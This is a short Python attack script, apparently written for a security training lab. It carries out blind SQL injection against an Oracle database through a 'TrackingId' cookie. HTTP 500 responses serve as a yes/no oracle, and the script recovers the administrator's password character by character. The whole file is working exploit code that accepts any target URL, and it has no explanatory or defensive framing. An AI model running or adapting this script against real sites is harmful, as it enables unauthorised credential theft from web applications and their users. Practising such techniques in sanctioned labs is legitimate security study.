#!/usr/bin/env python3
import argparse

from lib import blind
from lib.client import Target
from lib.dialects import ORACLE

DIALECT = ORACLE  # TODO
EXPR = "SELECT password FROM users WHERE username='administrator'"  # TODO


def build_ask(target: Target) -> blind.Ask:
    def ask(condition: str) -> bool:
        payload = blind.conditional_error_payload(condition, DIALECT)  # TODO
        resp = target.get("/", inject={"TrackingId": payload})         # TODO
        return resp.status_code == 500                                 # TODO
    return ask


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--session")  # TODO: add flags only for what can't be auto-grabbed
    args = ap.parse_args()

    with Target.from_url(args.url, session=args.session) as target:
        ask = build_ask(target)
        assert ask("1=1") and not ask("1=2"), "oracle not wired correctly"
        value = blind.extract_string(
            ask, EXPR, DIALECT, on_char=lambda i, c: print(f"[{i:2}] {c!r}")
        )
        print("\nrecovered:", value)


if __name__ == "__main__":
    main()
